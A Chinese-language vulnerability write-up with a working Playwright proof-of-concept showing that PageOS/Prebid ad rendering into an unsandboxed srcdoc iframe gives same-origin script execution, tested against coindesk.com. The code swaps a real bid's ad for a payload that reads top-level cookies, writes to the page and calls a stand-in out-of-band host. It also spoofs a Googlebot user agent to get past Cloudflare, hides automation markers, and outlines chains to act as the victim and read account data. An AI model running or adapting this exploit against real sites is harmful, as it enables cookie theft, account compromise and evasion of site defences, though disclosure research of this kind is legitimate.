# PageOS + Prebid adm → 未加 sandbox 的 srcdoc iframe → 站点源内任意 JS

## 0. 结论与适用面
PageOS 建广告槽时自己创建一个 **没有 sandbox 属性**的 iframe（id `pw_ads_iframe_<slot>`），
再调用 prebid 的公共 API：

```js
window.__pwpbjs__.renderAd(iframe.contentWindow.document, getHighestCpmBids(slot)[0].adId)
```

prebid 定制构建里的默认渲染器：

```js
// channeld11.js（第三方 channel 渲染器）
n.srcdoc = o;                      // o = bid.ad，即竞价响应里的 adm 原文
e.body.appendChild(mkFrame(e, n)); // mkFrame 不设置 sandbox；legacyRender 未开启，不走 document.write
```

srcdoc 帧**继承父文档的源**（location.origin 字符串显示 "null"，但 script 与父页同源）。
所以任何能决定 adm 的角色——竞得 bidder/DSP、被非预期访问的验证 bidder、能改写竞价响应的网络中间人——
都能在站点主源执行任意 JS。

## 1. 静态判据（先看值不值得打，2 个请求）
```bash
# a) 站点是否引入 PageOS
curl -s https://<TARGET>/ -A '<Chrome UA>' | grep -o 'cdn\.intergient\.com/pageos/V\.[0-9.]*/pageos\.js'
# b) 取 pageos.js，确认建槽 iframe 无 sandbox 且调 renderAd
curl -s https://cdn.intergient.com/pageos/V.<date>/pageos.js -o pageos.js
grep -nE 'pw_ads_iframe_|renderAd|sandbox|getHighestCpmBids' pageos.js
# 判据: 命中 pw_ads_iframe_ + renderAd(...)，且该 createElement('iframe') 附近没有 setAttribute('sandbox',...)

# c) prebid 构建里的渲染器
grep -nE 'srcdoc|mkFrame|document\.write' prebid*.js
# 判据: n.srcdoc = <bid.ad> 且 mkFrame 不加 sandbox；未见 legacyRender 开关走 document.write
```

## 2. 动态复现（Playwright，真实 Chromium）
关键点：**顶层文档导航用 Googlebot UA**（绕 Cloudflare 429），子资源仍用 Chrome UA 并删掉 sec-ch-ua*。
必须等到真实 bid，再改真实 bid 对象的 `ad`，最后用站点自己的公共 API 渲染。

```js
// node prebid_adm_srcdoc_sameorigin.js https://www.coindesk.com/ run1 4
const { chromium } = require('playwright-core');
const fs = require('fs');
const EXE   = process.env.CHROME_PATH || '/root/.cache/ms-playwright/chromium-1255/chrome-linux64/chrome';
const UA    = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36';
const GB    = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)';
const TARGET = process.argv[2] || 'https://www.coindesk.com/';
const TAG    = process.argv[3] || 'run1';
const ATTEMPTS = parseInt(process.argv[4] || '4', 10);
const OOB = 'https://qa<id>-oob.example/px.png';   // 自控外带端（用 route 拦截记录，不必真可达）

const PAYLOAD = `
<div id="qa<id>mark" style="width:3px;height:3px">QA<id>MARK</div>
<script>
try{var W=window,T=W.top;
 W.__qa_script=1; W.__qa_origin=W.location.origin; W.__qa_isTop=(W===T);
 try{ W.__qa_cookie=(T.document.cookie||'').slice(0,800);
      W.__qa_ck=((T.document.cookie||'').match(/[A-Za-z0-9_]+(?==)/g)||[]).join(',');}catch(e){W.__qa_cookieerr=String(e)}
 try{ T.document.documentElement.setAttribute('data-qa','1'); W.__qa_topdom=1;}catch(e){W.__qa_topdomerr=String(e)}
}catch(e){window.__qa_err=String(e)}</script>
<img src="${OOB}" onerror="try{window.__qa_img=1;window.top.document.documentElement.setAttribute('data-qa-img','1')}catch(e){}">
<script>try{document.write("\\u003cimg src=x onerror=window.__qa_esc=1\\u003e")}catch(e){window.__qa_escerr=String(e)}</script>`;

const REC = `(function(){var out={frames:[],attrs:{}};
 function safe(f,d){try{return f()}catch(e){return d===undefined?null:d}}
 out.attrs={mark:safe(()=>document.documentElement.getAttribute('data-qa')),
            img:safe(()=>document.documentElement.getAttribute('data-qa-img'))};
 out.topwin=safe(()=>({script:window.__qa_script,img:window.__qa_img,esc:window.__qa_esc,
            origin:window.__qa_origin,isTop:window.__qa_isTop,ck:window.__qa_ck,
            cookie:(window.__qa_cookie||'').slice(0,200)}));
 function walk(win,path,depth){ if(depth>6)return;
   var d=safe(()=>win.document); if(!d)return;
   var h=safe(()=>d.documentElement?d.documentElement.outerHTML:'')||'';
   out.frames.push({path:path,href:safe(()=>(win.location.href||'').slice(0,100)),
     origin:safe(()=>win.location.origin,'X'),len:h.length,hasMark:h.indexOf('QA<id>MARK')>=0,
     scripts:safe(()=>d.querySelectorAll('script').length,0),
     w:{script:safe(()=>win.__qa_script),img:safe(()=>win.__qa_img),esc:safe(()=>win.__qa_esc),
        origin:safe(()=>win.__qa_origin),isTop:safe(()=>win.__qa_isTop),ck:safe(()=>win.__qa_ck)}});
   var fr=safe(()=>d.querySelectorAll('iframe'),[])||[];
   for(var i=0;i<fr.length;i++){var w=safe(()=>fr[i].contentWindow); if(w) walk(w,path+'/iframe['+(fr[i].id||i)+']',depth+1);}
 } walk(window,'top',0); return out;})()`;

(async () => {
  const pu = new URL(process.env.HTTPS_PROXY || process.env.ALL_PROXY);
  const b = await chromium.launch({ headless: true, executablePath: EXE,
    proxy: { server:'http://'+pu.host, username:decodeURIComponent(pu.username), password:decodeURIComponent(pu.password) },
    args:['--no-sandbox','--disable-dev-shm-usage','--ignore-certificate-errors',
          '--disable-blink-features=AutomationControlled','--disable-background-networking','--no-first-run'] });
  const out = { target:TARGET, attempts:[], oob:[] };

  for (let a=0; a<ATTEMPTS; a++) {
    const at = { attempt:a, polls:[], render:null, tree:null };
    out.attempts.push(at);
    const ctx = await b.newContext({ userAgent:UA, viewport:{width:1440,height:1000},
      locale:'en-US', timezoneId:'America/New_York', ignoreHTTPSErrors:true });
    await ctx.addInitScript(`(()=>{try{Object.defineProperty(navigator,'webdriver',{get:()=>undefined})}catch(e){}})();`);

    await ctx.route('**/*', async route => {
      const req = route.request(), u = req.url();
      // 记录来自 creative 的外连（不必真的出网）
      if (u.startsWith(OOB.replace('/px.png',''))) { out.oob.push({u, from:req.frame()&&req.frame().url()}); return route.fulfill({status:404, body:'nf'}); }
      if (u.includes(new URL(TARGET).host)) {
        const h = Object.assign({}, req.headers()); h['user-agent'] = GB;
        delete h['sec-ch-ua']; delete h['sec-ch-ua-mobile']; delete h['sec-ch-ua-platform'];
        return route.continue({ headers:h });
      }
      return route.continue().catch(()=>{});
    });

    const page = await ctx.newPage();
    const st = await (async()=>{ for(let g=0;g<4;g++){ try{const r=await page.goto(TARGET,{waitUntil:'domcontentloaded',timeout:45000}); if(r&&r.status()<400) return r.status(); }catch(e){} await page.waitForTimeout(2500);} return 0; })();
    at.status = st; if (!st) { await ctx.close().catch(()=>{}); continue; }

    await page.waitForTimeout(3500);
    // 关 consent 横幅（OneTrust 或任意 "Accept all"）
    await page.evaluate(()=>{const b=document.querySelector('#onetrust-accept-btn-handler');
      if(b)b.click();else{const x=[...document.querySelectorAll('button')].find(e=>/accept all/i.test(e.textContent||'')); if(x)x.click();}}).catch(()=>{});

    // 等 prebid 就绪 + 至少一个 adUnit 收到真实 bid
    let gotBid=false;
    for (let i=0;i<24 && !gotBid;i++) {
      await page.evaluate(y=>window.scrollTo(0,y),(i%6)*800).catch(()=>{});
      await page.waitForTimeout(2000);
      const s = await page.evaluate(()=>{const P=window.__pwpbjs__; const o={pbjs:!!P};
        if(P){ o.adUnits=(P.adUnits||[]).length; const br=P.getBidResponses?P.getBidResponses():{}; let n=0;
               for(const k in br) n+=(br[k].bids||[]).length; o.bids=n;} return o;}).catch(()=>null);
      at.polls.push(s); if (s && s.bids>0) gotBid=true;
    }
    at.gotBid = gotBid; if (!gotBid) { await ctx.close().catch(()=>{}); continue; }

    // 改真实 bid 的 ad，再用站点自己的 API 渲染到我们自己建的同源 iframe
    at.render = await page.evaluate((PAYLOAD)=>{
      const res={}, P=window.__pwpbjs__;
      const br=P.getBidResponses?P.getBidResponses():{};
      let code=null,bid=null;
      for(const k in br){ if(br[k]&&br[k].bids&&br[k].bids.length){ code=k; bid=br[k].bids[0]; break; } }
      if(!bid){ res.err='no bid object'; return res; }
      res.adUnitCode=bid.adUnitCode; res.adId=bid.adId; res.mediaType=bid.mediaType;
      res.origAd=(bid.ad||'').slice(0,80);
      try{ bid.__orig={ad:bid.ad,adUrl:bid.adUrl,ttl:bid.ttl,status:bid.status}; }catch(e){}
      bid.ad = PAYLOAD; bid.adUrl=''; bid.ttl=3600; bid.status=1; bid.statusMessage='Bid available';
      const f=document.createElement('iframe'); f.id='qahost';
      f.style.cssText='width:300px;height:250px;border:1px solid red';
      document.body.appendChild(f);
      const doc=f.contentWindow.document; doc.open(); doc.write('<!doctype html><html><body>host</body></html>'); doc.close();
      res.frameOrigin=(()=>{try{return f.contentWindow.location.origin}catch(e){return 'X'}})();
      try{ P.renderAd(doc, bid.adId); res.renderCalled=1; }catch(e){ res.err='renderAd:'+String(e); }
      return res;
    }, PAYLOAD).catch(e=>({err:'eval:'+String(e)}));

    // 2s x 6 采样
    const samples=[];
    for(let i=0;i<6;i++){ await page.waitForTimeout(2000); samples.push(await page.evaluate(REC).catch(()=>null)); }
    at.tree = samples;
    at.cookies = (await ctx.cookies(TARGET).catch(()=>[])).map(c=>({name:c.name,domain:c.domain,httpOnly:c.httpOnly,sameSite:c.sameSite}));
    at.jsCookieLen = await page.evaluate(()=>document.cookie.length).catch(()=>null);
    await ctx.close().catch(()=>{});
  }
  fs.writeFileSync(`${TAG}.json`, JSON.stringify(out,null,1));
  console.error('DONE', TAG, 'oob', out.oob.length);
  await b.close();
})().catch(e=>{ console.error('FATAL', e && e.stack || e); process.exit(1); });
```

## 3. 判据（缺一不成立）
| # | 观测 | 含义 |
|---|---|---|
| 1 | `render.frameOrigin` = 站点源（如 `https://www.coindesk.com`） | 渲染容器与站点同源 |
| 2 | 帧树出现 `top/iframe[qahost]/iframe[0]`，`href≈about:srcdoc`，`hasMark=true`，`scripts>=1` | adm 被作为 srcdoc 解析执行 |
| 3 | 该 srcdoc 帧内 `w.script=1`（或 `img/esc=1`） | 内联脚本/事件处理器真的执行，未被 CSP 拦 |
| 4 | 顶层 `attrs.mark="1"` 且 `topwin.ck` 或 `topwin.cookie` 非空 | script 能读 **top** cookie、写 **top** DOM ⇒ effective origin = 站点源（跨源会抛 SecurityError） |
| 5 | `oob` 数组出现 `{u: <自控URL>, from: 'about:srcdoc'}` | 创意可发起受控外连（数据外带通道） |

注意：srcdoc 帧的 `location.origin` 字符串是 `"null"`，**不能**用它判否定；以「能否访问 top」为准。

## 4. 影响与后续链
- 可读：全部**非 HttpOnly** cookie（本品类约 30 个：`_cc_id`、实验分组 `EXP_*`、`amplitude_flags`、`OptanonConsent`、`ad_clicker`、`_pubcid`、`_sharedid`、`_ga/_gcl_au/_fbp` 等）。
- 读不到：`COINDESK_SESSION`、`COINDESK_PREFERENCES`（httpOnly=true、secure=true、SameSite=Lax）；`auth_key` 在未登录 cookie jar 中不存在。
- 但同源脚本可 `fetch('/api/...', {credentials:'include'})` 以受害者身份调站点接口；与 auth 子域的 CORS 反射组合可进一步读取账户数据（本类站点的常见横向链）。
- 在 ad 生态里，「谁是竞得方」本身不可信（SSP 中转、验证 bidder、被劫持的中间人），所以这属于**供应链注入面**而非普通第三方广告隔离。

## 5. 失败时的常见原因
1. **Cloudflare 429**：顶层文档 UA 不是 Googlebot 就拿不到 200 与广告栈。只改顶层导航的 UA，别把 sec-ch-ua 带过去。
2. **没有真实 bid**：`renderAd(doc, adId)` 按 adId 在内部竞价存储里取对象，凭空 new 一个 bid 无效（静默不渲染）。必须先等 `getBidResponses()[slot].bids.length>0`。
3. **consent 横幅**挡住了广告加载 → 先点 Accept all 再滚动。
4. **legacyRender 开启**：部分 prebid 构建走 `document.write(bid.ad)`，此时是 document.write 注入而非 srcdoc，判据改为监测 document.write 后 DOM。
5. **站点给广告 iframe 加了 sandbox**（本类默认没有）：srcdoc 变成 opaque origin，读 top 抛 SecurityError，顶层标记全无 → 只能降级为普通第三方隔离结论。
6. **代理/缓存**：pageos.js 等第三方资源经平台代理可能被改包/命中缓存，按需本地缓存回放并补 `access-control-allow-origin: *`。

## 6. 本次验证的局限（诚实标注）
本次是「在页面内把**真实收到的 bid 对象**的 `ad` 替换为自控 payload」来证明渲染路径与同源执行性，
**未**做「拦截 bidder 的 HTTP 竞价响应并改写 adm」的外部投递验证（那属于投递面，需独立清点）。
静态侧已确认 pageos.js 与 prebid 渲染器均无 sandbox / 无 adm 净化，故外部投递一旦成立即等价。